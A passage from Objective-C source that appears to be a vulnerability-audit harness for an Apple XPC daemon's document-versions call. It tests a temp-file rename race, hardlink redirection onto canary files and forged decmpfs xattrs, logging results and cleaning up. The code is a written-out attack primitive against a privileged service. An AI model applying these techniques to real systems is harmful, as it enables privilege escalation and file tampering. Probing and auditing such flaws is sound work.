                                                scRes = [NSString stringWithFormat:@"XPCERR(%ld:%@)", (long)err.code, err.localizedDescription];
                                                dispatch_semaphore_signal(scSem);
                                            }];
                                            NSDictionary *scInfo = @{
                                                @"kGSAdditionName": stgCases[sci].addName,
                                                @"kGSAdditionNameSpace": @"com.apple.documentversions"
                                            };
                                            void (^scBlk)(NSDictionary *, NSData *, NSData *, NSError *) = ^(NSDictionary *info, NSData *cd1, NSData *cd2, NSError *e) {
                                                id uVal = info[@"u"] ?: info[@"kGSAdditionURL"];
                                                if (uVal) createdUrl = [uVal description];
                                                NSString *d2Prev = @"";
                                                if (cd2.length > 0 && ((const char *)cd2.bytes)[cd2.length - 1] == '\0') {
                                                    const char *cd2s = (const char *)cd2.bytes;
                                                    d2Prev = [NSString stringWithFormat:@"('%s')", cd2s];
                                                    if (!openD2ExtData) {
                                                        openD2ExtData = [cd2 copy];
                                                        const char *cSemi = strrchr(cd2s, ';');
                                                        if (cSemi) openD2Path = [NSString stringWithUTF8String:cSemi + 1];
                                                    }
                                                }
                                                scRes = [NSString stringWithFormat:@"info=%lu u=%@ sID=%@ sz=%@ o=%@ d1=%lu d2=%lu%@ err=%@",
                                                         (unsigned long)info.count,
                                                         uVal ?: @"nil", info[@"sID"] ?: @"nil", info[@"sz"] ?: @"nil", info[@"o"] ?: @"nil",
                                                         (unsigned long)cd1.length, (unsigned long)cd2.length, d2Prev,
                                                         e ? e.localizedDescription : @"none"];
                                                dispatch_semaphore_signal(scSem);
                                            };
                                            ((void (*)(id, SEL, int64_t, NSFileHandle *, NSDictionary *, void (^)(NSDictionary *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                pSc, crAddSel, (int64_t)testRemoteId, sfh, scInfo, scBlk);
                                            dispatch_semaphore_wait(scSem, dispatch_time(DISPATCH_TIME_NOW, 1000 * NSEC_PER_MSEC));
                                            [sfh closeFile];
                                            [report appendFormat:@"  NSXPC(staged %s) createAddition: %@ url=%@\n",
                                             stgCases[sci].label, scRes, createdUrl ?: @"nil"];
                                        }
                                        [[NSFileManager defaultManager] removeItemAtPath:realStgFile error:nil];
                                        [[NSFileManager defaultManager] removeItemAtPath:realStgTravFile error:nil];
                                        [[NSFileManager defaultManager] removeItemAtPath:realStgDir error:nil];

                                        // CVE-2026-112487 staging ACL + _XXXXXX clone + decmpfs copyfile-hardlink audit (app-owned files only)
                                        [KPLog.shared append:@"[xpc.daemons] GS stagingAclCopy start"];
                                        int aclSetRc = -1, aclSetErr = 0, aclGotCnt = -1;
                                        __block int stgRaceWon = 0, stgTmpUid = -1, stgOpenWrOk = 0;
                                        int stgCopyMod = 0, stgCopyUid = -1;
                                        NSString *stgCopyBody = @"";
                                        {
                                            typedef int (*KPMbrUidFn)(uid_t, uuid_t);
                                            KPMbrUidFn mbrFn = (KPMbrUidFn)dlsym(RTLD_DEFAULT, "mbr_uid_to_uuid");
#if __has_include(<sys/acl.h>)
                                            typedef acl_t (*KPAclInitFn)(int);
                                            typedef int (*KPAclCreateEntryFn)(acl_t *, acl_entry_t *);
                                            typedef int (*KPAclSetTagFn)(acl_entry_t, acl_tag_t);
                                            typedef int (*KPAclSetQualFn)(acl_entry_t, const void *);
                                            typedef int (*KPAclGetPermsetFn)(acl_entry_t, acl_permset_t *);
                                            typedef int (*KPAclAddPermFn)(acl_permset_t, acl_perm_t);
                                            typedef int (*KPAclGetFlagsetFn)(acl_entry_t, acl_flagset_t *);
                                            typedef int (*KPAclAddFlagFn)(acl_flagset_t, acl_flag_t);
                                            typedef int (*KPAclSetFileFn)(const char *, acl_type_t, acl_t);
                                            typedef acl_t (*KPAclGetFileFn)(const char *, acl_type_t);
                                            typedef int (*KPAclGetEntryFn)(acl_t, int, acl_entry_t *);
                                            typedef int (*KPAclFreeFn)(void *);
                                            KPAclInitFn fnAclInit = (KPAclInitFn)dlsym(RTLD_DEFAULT, "acl_init");
                                            KPAclCreateEntryFn fnAclCe = (KPAclCreateEntryFn)dlsym(RTLD_DEFAULT, "acl_create_entry");
                                            KPAclSetTagFn fnAclTag = (KPAclSetTagFn)dlsym(RTLD_DEFAULT, "acl_set_tag_type");
                                            KPAclSetQualFn fnAclQual = (KPAclSetQualFn)dlsym(RTLD_DEFAULT, "acl_set_qualifier");
                                            KPAclGetPermsetFn fnAclGp = (KPAclGetPermsetFn)dlsym(RTLD_DEFAULT, "acl_get_permset");
                                            KPAclAddPermFn fnAclAp = (KPAclAddPermFn)dlsym(RTLD_DEFAULT, "acl_add_perm");
                                            KPAclGetFlagsetFn fnAclGf = (KPAclGetFlagsetFn)dlsym(RTLD_DEFAULT, "acl_get_flagset_np");
                                            KPAclAddFlagFn fnAclAf = (KPAclAddFlagFn)dlsym(RTLD_DEFAULT, "acl_add_flag_np");
                                            KPAclSetFileFn fnAclSf = (KPAclSetFileFn)dlsym(RTLD_DEFAULT, "acl_set_file");
                                            KPAclGetFileFn fnAclGfFile = (KPAclGetFileFn)dlsym(RTLD_DEFAULT, "acl_get_file");
                                            KPAclGetEntryFn fnAclGe = (KPAclGetEntryFn)dlsym(RTLD_DEFAULT, "acl_get_entry");
                                            KPAclFreeFn fnAclFree = (KPAclFreeFn)dlsym(RTLD_DEFAULT, "acl_free");
                                            if (mbrFn && fnAclInit && fnAclCe && fnAclTag && fnAclQual && fnAclGp && fnAclAp && fnAclGf && fnAclAf && fnAclSf && fnAclFree) {
                                                uuid_t myUuid = {0};
                                                if (mbrFn(getuid(), myUuid) == 0) {
                                                    acl_t acl = fnAclInit(1);
                                                    acl_entry_t ent = NULL;
                                                    if (acl && fnAclCe(&acl, &ent) == 0) {
                                                        fnAclTag(ent, ACL_EXTENDED_ALLOW);
                                                        fnAclQual(ent, myUuid);
                                                        acl_permset_t ps = NULL;
                                                        if (fnAclGp(ent, &ps) == 0) {
                                                            fnAclAp(ps, ACL_READ_DATA);
                                                            fnAclAp(ps, ACL_WRITE_DATA);
                                                            fnAclAp(ps, ACL_APPEND_DATA);
                                                            fnAclAp(ps, ACL_READ_EXTATTRIBUTES);
                                                            fnAclAp(ps, ACL_WRITE_EXTATTRIBUTES);
                                                        }
                                                        acl_flagset_t fs = NULL;
                                                        if (fnAclGf(ent, &fs) == 0) {
                                                            fnAclAf(fs, ACL_ENTRY_FILE_INHERIT);
                                                            fnAclAf(fs, ACL_ENTRY_DIRECTORY_INHERIT);
                                                        }
                                                        errno = 0;
                                                        aclSetRc = fnAclSf(liveStgPfx.fileSystemRepresentation, ACL_TYPE_EXTENDED, acl);
                                                        aclSetErr = (aclSetRc == 0) ? 0 : errno;
                                                    }
                                                    if (acl) fnAclFree(acl);
                                                }
                                            }
                                            if (fnAclGfFile && fnAclGe && fnAclFree) {
                                                acl_t curAcl = fnAclGfFile(liveStgPfx.fileSystemRepresentation, ACL_TYPE_EXTENDED);
                                                if (curAcl) {
                                                    aclGotCnt = 0;
                                                    acl_entry_t ge = NULL;
                                                    for (int wh = ACL_FIRST_ENTRY; fnAclGe(curAcl, wh, &ge) == 0; wh = ACL_NEXT_ENTRY) {
                                                        aclGotCnt++;
                                                    }
                                                    fnAclFree(curAcl);
                                                }
                                            }
#endif
                                            NSString *aclSrc = [liveStgPfx stringByAppendingPathComponent:@"kp5_acl_src.txt"];
                                            NSString *aclStolen = [liveStgPfx stringByAppendingPathComponent:@"kp5_acl_stolen.txt"];
                                            NSString *aclTmp = [aclSrc stringByAppendingString:@"_XXXXXX"];
                                            [@"acl_probe_src" writeToFile:aclSrc atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                            int aFd = open(aclSrc.fileSystemRepresentation, O_RDONLY);
                                            if (aFd >= 0) {
                                                NSFileHandle *aFh = [[NSFileHandle alloc] initWithFileDescriptor:aFd closeOnDealloc:YES];
                                                __block int pollDone = 0;
                                                dispatch_semaphore_t rSem = dispatch_semaphore_create(0);
                                                dispatch_queue_t rq = dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0);
                                                dispatch_async(rq, ^{
                                                    const char *tmpC = aclTmp.fileSystemRepresentation;
                                                    const char *stlC = aclStolen.fileSystemRepresentation;
                                                    for (int pi = 0; pi < 2500 && !pollDone; pi++) {
                                                        struct stat tst = {0};
                                                        if (lstat(tmpC, &tst) == 0) {
                                                            stgTmpUid = (int)tst.st_uid;
                                                            int wfd = open(tmpC, O_WRONLY);
                                                            if (wfd >= 0) {
                                                                stgOpenWrOk = 1;
                                                                close(wfd);
                                                            }
                                                            if (rename(tmpC, stlC) == 0) {
                                                                stgRaceWon = 1;
                                                            }
                                                            break;
                                                        }
                                                        usleep(20);
                                                    }
                                                    dispatch_semaphore_signal(rSem);
                                                });
                                                dispatch_semaphore_t aSem = dispatch_semaphore_create(0);
                                                id pAcl = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) { (void)err; dispatch_semaphore_signal(aSem); }];
                                                NSDictionary *aInfo = @{
                                                    @"kGSAdditionName": [NSString stringWithFormat:@"kp5_acl_%d", getpid()],
                                                    @"kGSAdditionNameSpace": @"com.apple.documentversions"
                                                };
                                                ((void (*)(id, SEL, int64_t, NSFileHandle *, NSDictionary *, void (^)(NSDictionary *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                    pAcl, crAddSel, (int64_t)testRemoteId, aFh, aInfo, ^(NSDictionary *info, NSData *cd1, NSData *cd2, NSError *e) {
                                                        (void)info; (void)cd1; (void)cd2; (void)e;
                                                        dispatch_semaphore_signal(aSem);
                                                    });
                                                dispatch_semaphore_wait(aSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                                pollDone = 1;
                                                dispatch_semaphore_wait(rSem, dispatch_time(DISPATCH_TIME_NOW, 300 * NSEC_PER_MSEC));
                                                [aFh closeFile];
                                            }
                                            // Test decmpfs fallback + hardlink destination in app-owned staging dir
                                            NSString *copySrc = [liveStgPfx stringByAppendingPathComponent:@"kp5_cpy_src.txt"];
                                            NSString *copySrcLnk = [liveStgPfx stringByAppendingPathComponent:@"kp5_cpy_src_lnk.txt"];
                                            NSString *copyTarget = [liveStgPfx stringByAppendingPathComponent:@"kp5_cpy_target.txt"];
                                            NSString *copyDst1 = [copySrc stringByAppendingString:@"_XXXXXX"];
                                            NSString *copyDst2 = [copySrcLnk stringByAppendingString:@"_XXXXXX"];
                                            [@"NEW_COPY_SRC" writeToFile:copySrc atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                            [@"ORIG_TARGET" writeToFile:copyTarget atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                            unlink(copySrcLnk.fileSystemRepresentation);
                                            unlink(copyDst1.fileSystemRepresentation);
                                            unlink(copyDst2.fileSystemRepresentation);
                                            link(copySrc.fileSystemRepresentation, copySrcLnk.fileSystemRepresentation);
                                            link(copyTarget.fileSystemRepresentation, copyDst1.fileSystemRepresentation);
                                            link(copyTarget.fileSystemRepresentation, copyDst2.fileSystemRepresentation);
                                            static const uint8_t decmpVal[11] = { 0x01, 0x00, 0x00, 0x00, 0x04, 0x00, 0x00, 0x00, 'r', 'a', 'w' };
                                            setxattr(copySrc.fileSystemRepresentation, "com.apple.decmpfs", decmpVal, sizeof(decmpVal), 0, 0);
                                            __block NSString *cpyCreateErr = @"none";
                                            int cFd = open(copySrc.fileSystemRepresentation, O_RDONLY);
                                            if (cFd >= 0) {
                                                NSFileHandle *cFh = [[NSFileHandle alloc] initWithFileDescriptor:cFd closeOnDealloc:YES];
                                                dispatch_semaphore_t cSem = dispatch_semaphore_create(0);
                                                id pCpy = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) { cpyCreateErr = err.localizedDescription ?: @"xpc"; dispatch_semaphore_signal(cSem); }];
                                                NSDictionary *cInfo = @{
                                                    @"kGSAdditionName": [NSString stringWithFormat:@"kp5_cpy_%d", getpid()],
                                                    @"kGSAdditionNameSpace": @"com.apple.documentversions"
                                                };
                                                ((void (*)(id, SEL, int64_t, NSFileHandle *, NSDictionary *, void (^)(NSDictionary *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                    pCpy, crAddSel, (int64_t)testRemoteId, cFh, cInfo, ^(NSDictionary *info, NSData *cd1, NSData *cd2, NSError *e) {
                                                        (void)info; (void)cd1; (void)cd2;
                                                        if (e) cpyCreateErr = e.localizedDescription ?: @"err";
                                                        dispatch_semaphore_signal(cSem);
                                                    });
                                                dispatch_semaphore_wait(cSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                                [cFh closeFile];
                                            }
                                            struct stat ctSt = {0};
                                            long long ctSz = -1; uint32_t ctMode = 0; uint32_t ctNlink = 0;
                                            if (stat(copyTarget.fileSystemRepresentation, &ctSt) == 0) {
                                                stgCopyUid = (int)ctSt.st_uid;
                                                ctSz = (long long)ctSt.st_size;
                                                ctMode = (uint32_t)ctSt.st_mode;
                                                ctNlink = (uint32_t)ctSt.st_nlink;
                                            }
                                            ssize_t ctXaSz = getxattr(copyTarget.fileSystemRepresentation, "com.apple.decmpfs", NULL, 0, 0, 0);
                                            NSData *ctData = [NSData dataWithContentsOfFile:copyTarget];
                                            NSString *readBack = ctData ? [[NSString alloc] initWithData:ctData encoding:NSUTF8StringEncoding] : nil;
                                            if (readBack) {
                                                stgCopyBody = readBack;
                                                stgCopyMod = ![readBack isEqualToString:@"ORIG_TARGET"];
                                            } else if (ctData) {
                                                stgCopyBody = [NSString stringWithFormat:@"bin(%lu)", (unsigned long)ctData.length];
                                                stgCopyMod = 1;
                                            }

                                            // Plain regular-file hardlink destination check (no decmpfs xattr, canary in tmp/)
                                            NSString *plSrc = [liveStgPfx stringByAppendingPathComponent:@"kp5_pl_src.txt"];
                                            NSString *plDst = [plSrc stringByAppendingString:@"_XXXXXX"];
                                            NSString *plCanary = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_pl_canary_%d.txt", getpid()]];
                                            [@"PLAIN_SRC_NEW" writeToFile:plSrc atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                            [@"CANARY_ORIG" writeToFile:plCanary atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                            unlink(plDst.fileSystemRepresentation);
                                            int plLinkRc = link(plCanary.fileSystemRepresentation, plDst.fileSystemRepresentation);
                                            int plLinkErr = (plLinkRc == 0) ? 0 : errno;
                                            __block NSString *plErr = @"none";
                                            __block int plOk = 0;
                                            int plFd = open(plSrc.fileSystemRepresentation, O_RDONLY);
                                            if (plFd >= 0) {
                                                NSFileHandle *plFh = [[NSFileHandle alloc] initWithFileDescriptor:plFd closeOnDealloc:YES];
                                                dispatch_semaphore_t pSem = dispatch_semaphore_create(0);
                                                id pPl = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) { plErr = err.localizedDescription ?: @"xpc"; dispatch_semaphore_signal(pSem); }];
                                                NSDictionary *plInfo = @{
                                                    @"kGSAdditionName": [NSString stringWithFormat:@"kp5_pl_%d", getpid()],
                                                    @"kGSAdditionNameSpace": @"com.apple.documentversions"
                                                };
                                                ((void (*)(id, SEL, int64_t, NSFileHandle *, NSDictionary *, void (^)(NSDictionary *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                    pPl, crAddSel, (int64_t)testRemoteId, plFh, plInfo, ^(NSDictionary *info, NSData *cd1, NSData *cd2, NSError *e) {
                                                        (void)cd1; (void)cd2;
                                                        plOk = (info != nil && !e) ? 1 : 0;
                                                        if (e) plErr = e.localizedDescription ?: @"err";
                                                        dispatch_semaphore_signal(pSem);
                                                    });
                                                dispatch_semaphore_wait(pSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                                [plFh closeFile];
                                            }
                                            struct stat plSt = {0};
                                            long long plSz = -1; int plUid = -1; uint32_t plMode = 0; uint32_t plNlink = 0;
                                            if (stat(plCanary.fileSystemRepresentation, &plSt) == 0) {
                                                plSz = (long long)plSt.st_size;
                                                plUid = (int)plSt.st_uid;
                                                plMode = (uint32_t)plSt.st_mode;
                                                plNlink = (uint32_t)plSt.st_nlink;
                                            }
                                            NSString *plBody = [NSString stringWithContentsOfFile:plCanary encoding:NSUTF8StringEncoding error:nil];
                                            unlink(plSrc.fileSystemRepresentation);
                                            unlink(plDst.fileSystemRepresentation);
                                            unlink(plCanary.fileSystemRepresentation);

                                            // 27.0.1 copyfile("%s_XXXXXX") write-through checks: nlink=2, valid inline decmpfs, and directory archive
                                            [KPLog.shared setBreadcrumb:@"xpc:rev:copyfileWrite"];
                                            [KPLog.shared append:@"[xpc.daemons] GS copyfileWrite start"];
                                            NSMutableArray<NSString *> *cfWriteHits = [NSMutableArray array];
                                            {
                                                NSString *n2Src = [liveStgPfx stringByAppendingPathComponent:@"kp5_n2_src.txt"];
                                                NSString *n2Alias = [liveStgPfx stringByAppendingPathComponent:@"kp5_n2_alias.txt"];
                                                NSString *n2Dst = [n2Src stringByAppendingString:@"_XXXXXX"];
                                                NSString *n2Canary = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_n2_canary_%d.txt", getpid()]];
                                                [@"N2_PAYLOAD_V113" writeToFile:n2Src atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                                [@"CANARY_N2_ORIG" writeToFile:n2Canary atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                                unlink(n2Alias.fileSystemRepresentation);
                                                unlink(n2Dst.fileSystemRepresentation);
                                                int n2AliRc = link(n2Src.fileSystemRepresentation, n2Alias.fileSystemRepresentation);
                                                int n2LnkRc = link(n2Canary.fileSystemRepresentation, n2Dst.fileSystemRepresentation);
                                                __block int n2Ok = 0; __block NSString *n2Err = @"none";
                                                int n2Fd = open(n2Src.fileSystemRepresentation, O_RDONLY);
                                                if (n2Fd >= 0) {
                                                    NSFileHandle *n2Fh = [[NSFileHandle alloc] initWithFileDescriptor:n2Fd closeOnDealloc:YES];
                                                    dispatch_semaphore_t n2Sem = dispatch_semaphore_create(0);
                                                    id pN2 = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) { n2Err = err.localizedDescription ?: @"xpc"; dispatch_semaphore_signal(n2Sem); }];
                                                    NSDictionary *n2Info = @{ @"kGSAdditionName": [NSString stringWithFormat:@"kp5_n2_%d", getpid()], @"kGSAdditionNameSpace": @"com.apple.documentversions" };
                                                    ((void (*)(id, SEL, int64_t, NSFileHandle *, NSDictionary *, void (^)(NSDictionary *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                        pN2, crAddSel, (int64_t)testRemoteId, n2Fh, n2Info, ^(NSDictionary *info, NSData *cd1, NSData *cd2, NSError *e) {
                                                            (void)cd1; (void)cd2;
                                                            n2Ok = (info != nil && !e) ? 1 : 0;
                                                            if (e) n2Err = e.localizedDescription ?: @"err";
                                                            dispatch_semaphore_signal(n2Sem);
                                                        });
                                                    dispatch_semaphore_wait(n2Sem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                                    [n2Fh closeFile];
                                                }
                                                struct stat n2St = {0};
                                                stat(n2Canary.fileSystemRepresentation, &n2St);
                                                NSString *n2Body = [NSString stringWithContentsOfFile:n2Canary encoding:NSUTF8StringEncoding error:nil];
                                                [cfWriteHits addObject:[NSString stringWithFormat:@"n2=(a=%d,l=%d,ok=%d,e=%@,uid=%d,sz=%lld,nl=%u,b=%@)",
                                                                        n2AliRc, n2LnkRc, n2Ok, n2Err, (int)n2St.st_uid, (long long)n2St.st_size, (unsigned)n2St.st_nlink, n2Body ?: @"nil"]];
                                                unlink(n2Src.fileSystemRepresentation);
                                                unlink(n2Alias.fileSystemRepresentation);
                                                unlink(n2Dst.fileSystemRepresentation);
                                                unlink(n2Canary.fileSystemRepresentation);
                                            }
                                            {
                                                NSString *dcSrc = [liveStgPfx stringByAppendingPathComponent:@"kp5_dc_src.txt"];
                                                NSString *dcDst = [dcSrc stringByAppendingString:@"_XXXXXX"];
                                                NSString *dcCanary = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_dc_canary_%d.txt", getpid()]];
                                                [@"DC_DISK_SRC" writeToFile:dcSrc atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                                [@"CANARY_DC_ORIG" writeToFile:dcCanary atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                                unlink(dcDst.fileSystemRepresentation);
                                                int dcLnkRc = link(dcCanary.fileSystemRepresentation, dcDst.fileSystemRepresentation);
                                                static const uint8_t validDecmp[36] = {
                                                    'f','p','m','c', 0x03,0x00,0x00,0x00, 0x13,0x00,0x00,0x00, 0x00,0x00,0x00,0x00,
                                                    0xff,'D','E','C','M','P','F','S','_','C','A','N','A','R','Y','_','D','A','T','A'
                                                };
                                                int dcXaRc = setxattr(dcSrc.fileSystemRepresentation, "com.apple.decmpfs", validDecmp, sizeof(validDecmp), 0, 0);
                                                __block int dcOk = 0; __block NSString *dcErr = @"none";
                                                int dcFd = open(dcSrc.fileSystemRepresentation, O_RDONLY);
                                                if (dcFd >= 0) {
                                                    NSFileHandle *dcFh = [[NSFileHandle alloc] initWithFileDescriptor:dcFd closeOnDealloc:YES];
                                                    dispatch_semaphore_t dcSem = dispatch_semaphore_create(0);
                                                    id pDc = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) { dcErr = err.localizedDescription ?: @"xpc"; dispatch_semaphore_signal(dcSem); }];
                                                    NSDictionary *dcInfo = @{ @"kGSAdditionName": [NSString stringWithFormat:@"kp5_dc_%d", getpid()], @"kGSAdditionNameSpace": @"com.apple.documentversions" };
                                                    ((void (*)(id, SEL, int64_t, NSFileHandle *, NSDictionary *, void (^)(NSDictionary *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                        pDc, crAddSel, (int64_t)testRemoteId, dcFh, dcInfo, ^(NSDictionary *info, NSData *cd1, NSData *cd2, NSError *e) {
                                                            (void)cd1; (void)cd2;
                                                            dcOk = (info != nil && !e) ? 1 : 0;
                                                            if (e) dcErr = e.localizedDescription ?: @"err";
                                                            dispatch_semaphore_signal(dcSem);
                                                        });
                                                    dispatch_semaphore_wait(dcSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                                    [dcFh closeFile];
                                                }
                                                struct stat dcSt = {0};
                                                stat(dcCanary.fileSystemRepresentation, &dcSt);
                                                NSString *dcBody = [NSString stringWithContentsOfFile:dcCanary encoding:NSUTF8StringEncoding error:nil];
                                                [cfWriteHits addObject:[NSString stringWithFormat:@"dc=(l=%d,xa=%d,ok=%d,e=%@,uid=%d,sz=%lld,nl=%u,b=%@)",
                                                                        dcLnkRc, dcXaRc, dcOk, dcErr, (int)dcSt.st_uid, (long long)dcSt.st_size, (unsigned)dcSt.st_nlink, dcBody ?: @"nil"]];
                                                unlink(dcSrc.fileSystemRepresentation);
                                                unlink(dcDst.fileSystemRepresentation);
                                                unlink(dcCanary.fileSystemRepresentation);
                                            }
                                            {
                                                NSString *arcDir = [liveStgPfx stringByAppendingPathComponent:@"kp5_arc_dir"];
                                                NSString *arcInner = [arcDir stringByAppendingPathComponent:@"inner.txt"];
                                                NSString *arcDst = [arcDir stringByAppendingString:@"_XXXXXX"];
                                                NSString *arcCanary = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_arc_canary_%d.txt", getpid()]];
                                                [[NSFileManager defaultManager] removeItemAtPath:arcDir error:nil];
                                                [[NSFileManager defaultManager] createDirectoryAtPath:arcDir withIntermediateDirectories:YES attributes:nil error:nil];
                                                [@"ARC_INNER_DATA" writeToFile:arcInner atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                                [@"CANARY_ARC_ORIG" writeToFile:arcCanary atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                                unlink(arcDst.fileSystemRepresentation);
                                                int arcLnkRc = link(arcCanary.fileSystemRepresentation, arcDst.fileSystemRepresentation);
                                                __block int arcOk = 0; __block NSString *arcErr = @"none";
                                                int arcFd = open(arcDir.fileSystemRepresentation, O_RDONLY | O_DIRECTORY);
                                                if (arcFd >= 0) {
                                                    NSFileHandle *arcFh = [[NSFileHandle alloc] initWithFileDescriptor:arcFd closeOnDealloc:YES];
                                                    dispatch_semaphore_t arcSem = dispatch_semaphore_create(0);
                                                    id pArc = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) { arcErr = err.localizedDescription ?: @"xpc"; dispatch_semaphore_signal(arcSem); }];
                                                    NSDictionary *arcInfo = @{ @"kGSAdditionName": [NSString stringWithFormat:@"kp5_arc_%d", getpid()], @"kGSAdditionNameSpace": @"com.apple.documentversions" };
                                                    ((void (*)(id, SEL, int64_t, NSFileHandle *, NSDictionary *, void (^)(NSDictionary *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                        pArc, crAddSel, (int64_t)testRemoteId, arcFh, arcInfo, ^(NSDictionary *info, NSData *cd1, NSData *cd2, NSError *e) {
                                                            (void)cd1; (void)cd2;
                                                            arcOk = (info != nil && !e) ? 1 : 0;
                                                            if (e) arcErr = e.localizedDescription ?: @"err";
                                                            dispatch_semaphore_signal(arcSem);
                                                        });
                                                    dispatch_semaphore_wait(arcSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                                    [arcFh closeFile];
                                                }
                                                struct stat arcSt = {0};
                                                stat(arcCanary.fileSystemRepresentation, &arcSt);
                                                NSString *arcBody = [NSString stringWithContentsOfFile:arcCanary encoding:NSUTF8StringEncoding error:nil];
                                                [cfWriteHits addObject:[NSString stringWithFormat:@"arc=(l=%d,ok=%d,e=%@,uid=%d,sz=%lld,nl=%u,b=%@)",
                                                                        arcLnkRc, arcOk, arcErr, (int)arcSt.st_uid, (long long)arcSt.st_size, (unsigned)arcSt.st_nlink, arcBody ?: @"nil"]];
                                                [[NSFileManager defaultManager] removeItemAtPath:arcDir error:nil];
                                                unlink(arcDst.fileSystemRepresentation);
                                                unlink(arcCanary.fileSystemRepresentation);
                                            }
                                            // nlink=2 + valid inline 'fpmc' type-3 decmpfs, nlink=2 + benign xattr, and UF_COMPRESSED (st_nlink=1 & 2)
                                            {
                                                NSString *ndSrc = [liveStgPfx stringByAppendingPathComponent:@"kp5_nd_src.txt"];
                                                NSString *ndAlias = [liveStgPfx stringByAppendingPathComponent:@"kp5_nd_alias.txt"];
                                                NSString *ndDst = [ndSrc stringByAppendingString:@"_XXXXXX"];
                                                NSString *ndCanary = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_nd_canary_%d.txt", getpid()]];
                                                [@"ND_PAYLOAD_V114" writeToFile:ndSrc atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                                [@"CANARY_ND_ORIG" writeToFile:ndCanary atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                                unlink(ndAlias.fileSystemRepresentation);
                                                unlink(ndDst.fileSystemRepresentation);
                                                int ndAliRc = link(ndSrc.fileSystemRepresentation, ndAlias.fileSystemRepresentation);
                                                int ndLnkRc = link(ndCanary.fileSystemRepresentation, ndDst.fileSystemRepresentation);
                                                static const uint8_t validDecmpN2[36] = {
                                                    'f','p','m','c', 0x03,0x00,0x00,0x00, 0x13,0x00,0x00,0x00, 0x00,0x00,0x00,0x00,
                                                    0xff,'N','D','_','C','O','P','Y','F','I','L','E','_','V','1','1','4','_','O','K'
                                                };
                                                int ndXaRc = setxattr(ndSrc.fileSystemRepresentation, "com.apple.decmpfs", validDecmpN2, sizeof(validDecmpN2), 0, 0);
                                                __block int ndOk = 0; __block NSString *ndErr = @"none";
                                                int ndFd = open(ndSrc.fileSystemRepresentation, O_RDONLY);
                                                if (ndFd >= 0) {
                                                    NSFileHandle *ndFh = [[NSFileHandle alloc] initWithFileDescriptor:ndFd closeOnDealloc:YES];
                                                    dispatch_semaphore_t ndSem = dispatch_semaphore_create(0);
                                                    id pNd = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) { ndErr = err.localizedDescription ?: @"xpc"; dispatch_semaphore_signal(ndSem); }];
                                                    NSDictionary *ndInfo = @{ @"kGSAdditionName": [NSString stringWithFormat:@"kp5_nd_%d", getpid()], @"kGSAdditionNameSpace": @"com.apple.documentversions" };
                                                    ((void (*)(id, SEL, int64_t, NSFileHandle *, NSDictionary *, void (^)(NSDictionary *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                        pNd, crAddSel, (int64_t)testRemoteId, ndFh, ndInfo, ^(NSDictionary *info, NSData *cd1, NSData *cd2, NSError *e) {
                                                            (void)cd1; (void)cd2;
                                                            ndOk = (info != nil && !e) ? 1 : 0;
                                                            if (e) ndErr = e.localizedDescription ?: @"err";
                                                            dispatch_semaphore_signal(ndSem);
                                                        });
                                                    dispatch_semaphore_wait(ndSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                                    [ndFh closeFile];
                                                }
                                                struct stat ndSt = {0};
                                                stat(ndCanary.fileSystemRepresentation, &ndSt);
                                                NSString *ndBody = [NSString stringWithContentsOfFile:ndCanary encoding:NSUTF8StringEncoding error:nil];
                                                [cfWriteHits addObject:[NSString stringWithFormat:@"n2dc=(a=%d,l=%d,xa=%d,ok=%d,e=%@,uid=%d,sz=%lld,nl=%u,b=%@)",
                                                                        ndAliRc, ndLnkRc, ndXaRc, ndOk, ndErr, (int)ndSt.st_uid, (long long)ndSt.st_size, (unsigned)ndSt.st_nlink, ndBody ?: @"nil"]];
                                                unlink(ndSrc.fileSystemRepresentation);
                                                unlink(ndAlias.fileSystemRepresentation);
                                                unlink(ndDst.fileSystemRepresentation);
                                                unlink(ndCanary.fileSystemRepresentation);
                                            }
                                            {
                                                NSString *nxSrc = [liveStgPfx stringByAppendingPathComponent:@"kp5_nx_src.txt"];
                                                NSString *nxAlias = [liveStgPfx stringByAppendingPathComponent:@"kp5_nx_alias.txt"];
